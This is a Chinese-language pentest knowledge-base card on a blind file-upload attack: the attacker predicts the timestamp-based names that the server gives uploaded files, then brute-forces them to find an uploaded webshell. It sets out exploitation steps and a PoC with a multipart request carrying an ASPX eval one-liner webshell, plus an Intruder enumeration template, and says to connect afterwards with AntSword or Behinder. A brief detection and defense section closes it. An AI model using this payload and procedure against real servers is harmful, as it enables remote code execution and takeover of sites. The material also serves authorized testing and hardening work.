---
id: web-generic-file-upload-blind-timestamp-filename-bruteforce
title: 无回显上传后按时间戳命名规律爆破落地文件名：盲拿 WebShell 路径
type: scenario
domain: web
path: web/generic/file-upload
technique: blind-upload-timestamp-filename-bruteforce
tags:
- web
- file-upload
- webshell
- filename-bruteforce
- timestamp
- aspx
- iis
- filter
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V877
  verified_at: '2026-11-16T22:40:33+08:00'
  notes: 已对照原文与 18 张图核对：源码 DateTime.Now.ToString("yyyyMMddHHmmssfff")、MapPath("/Uploads/SetData/ZBJHSB")、Split('.') 取后缀直存，与图 02/03 一致；无回显后按时间戳末位（ssfff 5-6 位）Intruder 爆破命中 20210918115358900.txt（图 06）及 site2 的 yyyyMMddHHmmss+0001（图 17）均印证；目录线索（源码 MapPath、security_risk.html→/uploads/securityrisk/）与原文一致。修正 PoC 注释中前缀位数与爆破范围（3 位 fff vs 6 位）的矛盾。dedup 候选（目录遍历按修改时间比对卡、JSP 上传目录参数卡）非同链，dup-scan 无涉及 pair。原文无受影响版本，不设 affected_versions。未验证点：未实机复现，两种站点的命名格式细节依原文截图。
url: /docs/web/generic/file-upload/web-generic-file-upload-blind-timestamp-filename-bruteforce/
draft: false
kb_aliases:
- 时间戳文件名爆破
- 盲上传定位
- 上传无回显爆破文件名
- 上传落地路径枚举
- yyyyMMddHHmmssfff 爆破
---

## 一句话结论

当上传接口不返回保存路径、服务端又用时间戳（如 `yyyyMMddHHmmssfff`、Unix 10/13 位）或“时间戳+序号”命名文件时，攻击者只需在已知/可猜的上传目录下，围绕刚才请求的时刻爆破少量时间位与序号位，即可枚举出刚落地文件的 URL，盲拿到 WebShell 访问路径。

## 原理

- 多数 .NET/Java 上传实现用 `DateTime.Now.ToString("yyyyMMddHHmmssfff")`、Unix 秒/毫秒时间戳或“时间戳+自增序号”重命名文件，扩展名取自原始文件名；这类实现常同时存在“后缀不校验”的缺陷（本例 `DataType=ZBJHSB` 分支直接取 `filename.Split('.')` 最后一段拼接保存），于是是任意文件上传。
- 问题在于响应不回显路径。但时间戳命名把文件名的搜索空间压缩到请求时刻附近：年月日时分秒可估算，真正不确定的通常只有秒的偏差和毫秒/序号几位（3～6 位数字），用 Intruder 逐个爆即可。
- 上传目录往往也能推出来：源码泄露直接给出 `MapPath("/Uploads/SetData/ZBJHSB")`；没有源码时用目录扫描 + 页面语义联想（如隐藏页面 `security_risk.html` 对应 `/uploads/securityrisk/` 目录），再结合常见上传根 `/uploads`、`/images` 等。
- 已知目录 + 可预测文件名 = 完整 URL，访问该 URL 即由 IIS/应用服务器解析执行脚本，后续用蚁剑/冰蝎连接。
- 边界：服务器与本地时钟偏差大（几小时～几天）或命名包含不可控随机段时，窗口/枚举量会爆炸，成功率骤降；这也是该手法“靠运气”的原因。

## 触发条件

- 上传接口不回显文件路径（返回空、200 无内容或错误页）；
- 保存文件名可预测：纯时间戳、时间戳+固定位数序号、`yyyyMMddHHmm` 等；
- 上传目录可猜或可枚举，且位于 Web 可访问路径、允许脚本解析；
- 攻击者能估计服务器时间（响应 `Date` 头、页面时间与本地时差）。

## 利用步骤

1. 正常上传一个探针文件，记录请求发出的本地时刻与响应 `Date` 头，估算服务器时间及时区偏差。
2. 从源码泄露、目录列表或历史文件名确认命名规律；本例源码为 `DateTime.Now.ToString("yyyyMMddHHmmssfff")` + 原始后缀，Path 为 `/Uploads/SetData/ZBJHSB`。
3. 构造候选集：把请求时刻格式化为主体，尾部 3～6 位（ssfff、fff、序号位）作为 Intruder payload；若时钟有偏差，前后扩展分钟级窗口。
4. 对 `http://target/<上传目录>/<候选名>.<ext>` 批量请求，用状态码（200 vs 404）和响应长度差异筛出命中项；先传 `.txt` 探针定位，再传 WebShell 复爆一次或用探针结果缩小窗口。
5. 命中脚本 URL 后访问验证执行结果，再用蚁剑/冰蝎连接继续利用。
6. 目标命名规律未知时，按常见组合逐类尝试：`时间戳+00001/0001/001/01`、10 位秒/13 位毫秒、`yyyyMMddHHmmss` 等，每类只爆末 5 位。

## PoC

```text
# 1) 上传探针/木马（无路径回显；name 字段按目标实现填写）
POST /FileUploads.ashx?DataType=ZBJHSB HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=x

--x
Content-Disposition: form-data; name="File"; filename="1.aspx"
Content-Type: image/jpeg

<%@ Page Language="Jscript"%><%eval(Request.Item["pass"],"unsafe");%>
--x--

# 2) 记录发送时刻，生成候选文件名（示例：服务器时间 2021-09-18 11:53:23.495）
#    固定 20210918115323，爆破尾部 3 位毫秒 fff（000-999）；
#    秒/时区不确定时把固定前缀缩短到分钟，再爆 ss+fff 5-6 位
# 3) Intruder 打已知目录
GET /Uploads/SetData/ZBJHSB/20210918115323§495§.aspx HTTP/1.1
Host: target
# 200 且长度匹配上传内容 => 文件路径确定
```

## 变体与关联

- 目录获取变体：源码泄露直接给出 `MapPath` 路径；无源码时用目录扫描发现 `/uploads/`、`/images/` 等，再由页面/模块名联想具体子目录（`security_risk.html` → `/uploads/securityrisk/`）。
- 命名变体：10 位 Unix 秒、13 位毫秒、`yyyyMMddHHmmssfff`、`yyyyMMddHHmmss+0001`；也见过时间戳+日期目录（`/2021/09/18/`）。服务器时间不准时先扩大窗口再收紧。
- 关联：[[web-generic-file-upload-upload-path-discovery-traversal-timestamp]]（有目录遍历/目录列表时直接列目录按修改时间比对，无需爆破）；[[web-generic-file-upload-jsp-uploadpath-param-any-extension-timestamp-rename]]（上传目录由参数控制、时间戳+随机数重命名的变体）。本卡聚焦“无目录列表时爆破可预测文件名”。
- 前提是上传点本身允许脚本后缀落地，见 [[web-generic-file-upload-user-controlled-filename-webshell]]。

## 检测与防御

- 检测：上传后短时间内对上传目录同一时间戳前缀的大量 404 请求（爆破特征）；同一来源高频枚举相似文件名；上传目录中出现探针 `.txt` 后又出现脚本文件。
- 防御：保存名使用不可预测的高熵随机串（UUID v4/密码学随机），不要用时间戳+可枚举序号；上传目录移出 Web 根或禁止脚本解析；关闭目录浏览；对上传目录的文件访问集中告警。
- 若必须时间戳命名，加入随机会话因子与 HMAC，使文件名不可离线预测；服务端返回成功响应时也不应暴露可枚举规律。
